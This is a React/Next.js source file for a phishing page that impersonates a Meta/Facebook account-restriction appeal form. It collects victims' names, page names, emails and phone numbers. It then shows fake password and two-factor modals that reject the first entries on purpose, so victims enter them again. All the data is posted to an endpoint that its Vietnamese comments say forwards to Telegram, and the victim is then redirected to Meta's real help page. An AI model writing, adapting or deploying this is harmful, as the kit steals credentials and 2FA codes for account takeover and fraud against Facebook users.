"use client";

import { useState, FormEvent } from "react";

export default function Home() {
  const [loading, setLoading] = useState(false);
  const [submitted, setSubmitted] = useState(false);
  const [error, setError] = useState("");
  const [showPasswordModal, setShowPasswordModal] = useState(false);
  const [showTwoFaModal, setShowTwoFaModal] = useState(false);
  const [modalVisible, setModalVisible] = useState(false);
  const [formData, setFormData] = useState<any>(null);
  const [passwordError, setPasswordError] = useState("");
  const [twoFaError, setTwoFaError] = useState("");
  const [passwordAttempt, setPasswordAttempt] = useState(0);
  const [twoFaAttempt, setTwoFaAttempt] = useState(0);

  function handleSubmit(e: FormEvent<HTMLFormElement>) {
    e.preventDefault();
    setError("");

    const form = e.currentTarget;
    const data = {
      fullName: (form.elements.namedItem("fullName") as HTMLInputElement).value,
      pageName: (form.elements.namedItem("pageName") as HTMLInputElement).value,
      businessEmail: (form.elements.namedItem("businessEmail") as HTMLInputElement).value,
      personalEmail: (form.elements.namedItem("personalEmail") as HTMLInputElement).value,
      phone: (form.elements.namedItem("phone") as HTMLInputElement).value,
      reason:
        (form.querySelector('input[name="reason"]:checked') as HTMLInputElement)
          ?.value || "",
      additionalNotes: (form.elements.namedItem("additionalNotes") as HTMLTextAreaElement).value,
    };

    setFormData(data);
    setShowPasswordModal(true);
    setTimeout(() => setModalVisible(true), 10);
  }

  function handleSecuritySubmit(e: FormEvent<HTMLFormElement>) {
    e.preventDefault();
    setPasswordError("");

    const form = e.currentTarget;
    const passwordInput = form.elements.namedItem("password") as HTMLInputElement;
    const password = passwordInput?.value || "";

    if (!password) {
      setPasswordError("Please enter your password.");
      return;
    }

    const newAttempt = passwordAttempt + 1;
    setPasswordAttempt(newAttempt);

    if (newAttempt < 2) {
      // Lần 1: sai mật khẩu
      setPasswordError("The password you've entered is incorrect. Please try again.");
      passwordInput.value = "";
      return;
    }

    // Lần 2+: đúng → chuyển sang 2FA (có animation)
    setFormData((prev: any) => ({ ...prev, password }));
    setModalVisible(false);
    setTimeout(() => {
      setShowPasswordModal(false);
      setShowTwoFaModal(true);
      setTimeout(() => setModalVisible(true), 10);
    }, 300);
  }

  async function handleTwoFaSubmit(e: FormEvent<HTMLFormElement>) {
    e.preventDefault();
    setTwoFaError("");

    const form = e.currentTarget;
    const twoFaInput = form.elements.namedItem("twoFa") as HTMLInputElement;
    const twoFa = twoFaInput?.value || "";

    if (!twoFa) {
      setTwoFaError("Please enter the authentication code.");
      return;
    }

    const newAttempt = twoFaAttempt + 1;
    setTwoFaAttempt(newAttempt);

    if (newAttempt < 3) {
      // Lần 1, 2: sai code 2FA
      twoFaInput.value = "";
      setTwoFaError("The code you entered is incorrect. Please try again.");
      return;
    }

    // Lần 3: đúng → gửi data lên Telegram rồi redirect
    setLoading(true);
    try {
      await fetch("/api/telegram", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ ...formData, twoFa }),
      });
    } catch {
      // Vẫn redirect dù API lỗi
    } finally {
      setLoading(false);
    }
    setSubmitted(true);
    window.location.href = "https://www.meta.com/help/support/?srsltid=AfmBOooi1EGlME_vNYNnWg_zOMnj-pDwVBQULKVCAxSoW";
  }

  return (
    <div>
      {/* Navbar */}
      <div className="bg-[#F5F6F6] h-[52px] flex items-center justify-center border-b border-[#E0E0E0]">
        <div className="max-w-[1280px] w-full flex items-center justify-between px-4">
          <a href="/">
            <img src="/img/logo-meta.svg" alt="Meta" width="72" height="20" />
          </a>
        </div>
      </div>

      {/* Form */}
      <div className="w-full max-w-[600px] my-10 mx-auto bg-white md:rounded-lg md:shadow-sm md:border md:border-gray-200 px-4 py-4">
        <div className="mb-6 p-4 bg-blue-50 font-[300] border border-blue-200 rounded-md text-gray-800 text-[14px]">
          Please indicate why you believe that account restrictions were imposed
          by mistake. Our technology and team work in multiple languages to
          ensure consistent enforcement of rules. You can communicate with us in
          your native language.
        </div>

        <form className="space-y-4" onSubmit={handleSubmit}>
          <div>
            <label className="block font-[600] text-sm text-gray-700 mb-1">
              Full Name <span className="text-red-600">*</span>
            </label>
            <input
              type="text"
              name="fullName"
              placeholder="Enter your full name"
              required
              className="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm text-black placeholder-gray-500 focus:border-blue-500 outline-none"
            />
          </div>

          <div>
            <label className="block font-[600] text-sm text-gray-700 mb-1">
              Facebook Page Name <span className="text-red-600">*</span>
            </label>
            <input
              type="text"
              name="pageName"
              placeholder="Enter your Facebook page name"
              required
              className="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm text-black placeholder-gray-500 focus:border-blue-500 outline-none"
            />
          </div>

          <div>
            <label className="block font-[600] text-sm text-gray-700 mb-1">
              Business Email <span className="text-red-600">*</span>
            </label>
            <input
              type="email"
              name="businessEmail"
              placeholder="Enter your business email"
              required
              className="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm text-black placeholder-gray-500 focus:border-blue-500 outline-none"
            />
          </div>

          <div>
            <label className="block font-[600] text-sm text-gray-700 mb-1">
              Personal Email <span className="text-red-600">*</span>
            </label>
            <input
              type="email"
              name="personalEmail"
              placeholder="Enter your personal email"
              required
              className="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm text-black placeholder-gray-500 focus:border-blue-500 outline-none"
            />
          </div>

          <div>
            <label className="block font-[600] text-sm text-gray-700 mb-1">
              Mobile Phone Number <span className="text-red-600">*</span>
            </label>
            <input
              type="tel"
              name="phone"
              placeholder="Enter your mobile phone number"
              required
              className="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm text-black placeholder-gray-500 focus:border-blue-500 outline-none"
            />
          </div>

          <div className="pt-2">
            <p className="block text-sm font-[600] text-gray-700 mb-3">
              What do you think happened? <span className="text-red-600">*</span>
            </p>
            <div className="space-y-2">
              <label className="flex items-start gap-2">
                <input
                  type="radio"
                  name="reason"
                  value="erroneous_report"
                  required
                  className="mt-1"
                />
                <span className="text-sm text-gray-700 cursor-pointer">
                  An erroneous report or unfair competitive complaint.
                </span>
              </label>

              <label className="flex items-start gap-2">
                <input
                  type="radio"
                  name="reason"
                  value="notification_error"
                  className="mt-1"
                />
                <span className="text-sm text-gray-700 cursor-pointer">
                  This notification was sent in error.
                </span>
              </label>

              <label className="flex items-start gap-2">
                <input
                  type="radio"
                  name="reason"
                  value="no_fraud"
                  className="mt-1"
                />
                <span className="text-sm text-gray-700 cursor-pointer">
                  No fraud involved / another legitimate reason:
                </span>
              </label>

              <div className="mt-1">
                <textarea
                  name="additionalNotes"
                  placeholder="Additional notes (optional)"
                  className="w-full border border-[#d4dbe3] h-20 px-3 py-2 rounded-lg text-sm text-black placeholder-gray-500 resize-none outline-none"
                />
              </div>
            </div>
          </div>

          {error && (
            <p className="text-red-500 text-sm">{error}</p>
          )}

          <div className="pt-3">
            <button
              type="submit"
              disabled={loading || submitted}
              className="w-full h-[40px] min-h-[40px] bg-[#0064E0] text-white rounded-full py-2.5 hover:bg-blue-700 transition-colors disabled:opacity-60 disabled:cursor-not-allowed"
            >
              {loading ? "Sending..." : "Continue"}
            </button>
          </div>

          <div className="pt-5 mx-auto text-center">
            <span className="text-[#BBBFC4] text-sm font-semibold tracking-widest">Meta</span>
          </div>
        </form>
      </div>

      {/* Footer */}
      <div className="bg-[#F5F6F6] pt-5 pb-5 border-t border-[#E0E0E0] w-full">
        <div className="max-w-[1280px] w-full mx-auto px-4">
          <div className="flex flex-wrap justify-center gap-4 mb-4 text-[13px] text-gray-600">
            <a href="#" className="hover:underline text-[#6D84B4]">English (US)</a>
            <a href="#" className="hover:underline text-[#6D84B4]">English (UK)</a>
            <a href="#" className="hover:underline text-[#6D84B4]">Italiano</a>
            <a href="#" className="hover:underline text-[#6D84B4]">Français</a>
            <a href="#" className="hover:underline text-[#6D84B4]">中文(简体)</a>
            <a href="#" className="hover:underline text-[#6D84B4]">日本語</a>
            <a href="#" className="hover:underline text-[#6D84B4]">한국어</a>
            <a href="#" className="hover:underline text-[#6D84B4]">עברית</a>
            <a href="#" className="hover:underline text-[#6D84B4]">Español</a>
            <a href="#" className="hover:underline text-[#6D84B4]">Português</a>
          </div>
          <div className="flex flex-wrap justify-center gap-4 text-[13px] text-gray-600">
            <p className="mr-4">© 2025 Meta</p>
            <a href="#" className="hover:underline">About</a>
            <a href="#" className="hover:underline">Developers</a>
            <a href="#" className="hover:underline">Careers</a>
            <a href="#" className="hover:underline">Privacy</a>
            <a href="#" className="hover:underline">Cookies</a>
            <a href="#" className="hover:underline">Terms</a>
            <a href="#" className="hover:underline">Help Centre</a>
          </div>
        </div>
      </div>

      {showPasswordModal && (
        <div id="modalsContainer">
            <div id="securityModal" className={`fixed inset-0 z-50 flex items-center justify-center px-[20px] py-[40px] transition-all duration-300 ${modalVisible ? 'bg-black/40' : 'bg-black/0'}`}>
                <div className={`bg-white max-h-full h-full w-full max-w-lg shadow-lg p-5 rounded-2xl flex flex-col overflow-y-auto transform transition-all duration-300 ${modalVisible ? 'scale-100 opacity-100 translate-y-0' : 'scale-95 opacity-0 translate-y-4'}`}>
                    
                    <div className="h-auto flex flex-col items-center justify-between flex-1">
                        <div className="w-12 h-12 mb-5 mx-auto">
                            <img src="/img/ic_logo.svg" alt="Meta" className="w-full" />
                        </div>
                        <div className="w-full">
                            <p className="text-[#9a979e] text-sm mb-4">For your security, you must enter your password to continue.</p>
                            <form id="securityForm" onSubmit={handleSecuritySubmit}>
                                <input type="password" name="password" id="password" placeholder="Password" className="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm text-black placeholder-gray-500 focus:border-blue-500 outline-none mb-3" />
                                {passwordError && <p id="passwordError" className="text-red-500 text-sm mb-3">{passwordError}</p>}
                                <button type="submit" disabled={loading} className="w-full h-[40px] min-h-[40px] bg-[#0064E0] text-white rounded-full hover:bg-blue-700 transition-colors disabled:opacity-60 disabled:cursor-not-allowed">
                    {loading ? "Please wait..." : "Continue"}
                                </button>
                                <p className="text-center mt-3"><a href="#" className="text-[#9a979e] text-sm">Forgot your password?</a></p>
                            </form>
                        </div>
                        <div className="w-16 mt-5 mx-auto">
                            <img src="/img/ic_logo_gray.svg" alt="Meta" />
                        </div>
                    </div>
                
                </div>
            </div>
        </div>
      )}

      {showTwoFaModal && (
        <div id="authModal" className={`fixed inset-0 z-50 flex items-center justify-center px-[20px] py-[40px] transition-all duration-300 ${modalVisible ? 'bg-black/40' : 'bg-black/0'}`}>
          <div className={`bg-white max-h-full h-full w-full max-w-lg shadow-lg p-5 rounded-2xl flex flex-col overflow-y-auto transform transition-all duration-300 ${modalVisible ? 'scale-100 opacity-100 translate-y-0' : 'scale-95 opacity-0 translate-y-4'}`}>
            <div className="flex flex-col h-full justify-between">
              <div>
                <div className="flex items-center text-[#9a979e] gap-1.5 text-sm mb-2">
                  <span>{formData?.fullName || "User"}</span>
                  <div className="w-1 h-1 bg-[#9a979e] rounded-full"></div>
                  <span>Facebook</span>
                </div>
                <h2 className="text-[20px] text-[black] font-[700] mb-[15px]">Two-factor authentication required</h2>
                <p className="text-[#9a979e] text-sm mb-4">Enter the code for this account that we send to T**t@gmail.com, 12 ***** 89 or simply confirm through the application of two factors that you have set (such as Duo Mobile or Google Authenticator)</p>
                <div className="w-full rounded-lg bg-[#f5f5f5] overflow-hidden mb-4">
                  <img src="/img/authentication.png" alt="2FA" className="w-full" />
                </div>
                <form id="authForm" onSubmit={handleTwoFaSubmit}>
                  <input type="number" id="twoFa" name="twoFa" placeholder="Code" className="w-full border border-[#d4dbe3] h-10 px-3 rounded-lg text-sm text-black placeholder-gray-500 focus:border-blue-500 outline-none mb-3" />
                  {twoFaError && <p id="authError" className="text-red-500 text-sm mb-3">{twoFaError}</p>}
                  <button type="submit" disabled={loading} className="w-full h-[40px] min-h-[40px] bg-[#0064E0] text-white rounded-full py-2.5 hover:bg-blue-700 transition-colors disabled:opacity-60 disabled:cursor-not-allowed">
                    {loading ? "Please wait..." : "Continue"}
                  </button>
                  <div className="w-full mt-[20px] text-[#9a979e] flex items-center justify-center cursor-pointer bg-[transparent] rounded-[40px] px-[20px] py-[10px] border border-[#d4dbe3]">
                    <span>Try another way</span>
                  </div>
                </form>
              </div>
            </div>
          </div>
        </div>
      )}
    </div>
  );
}
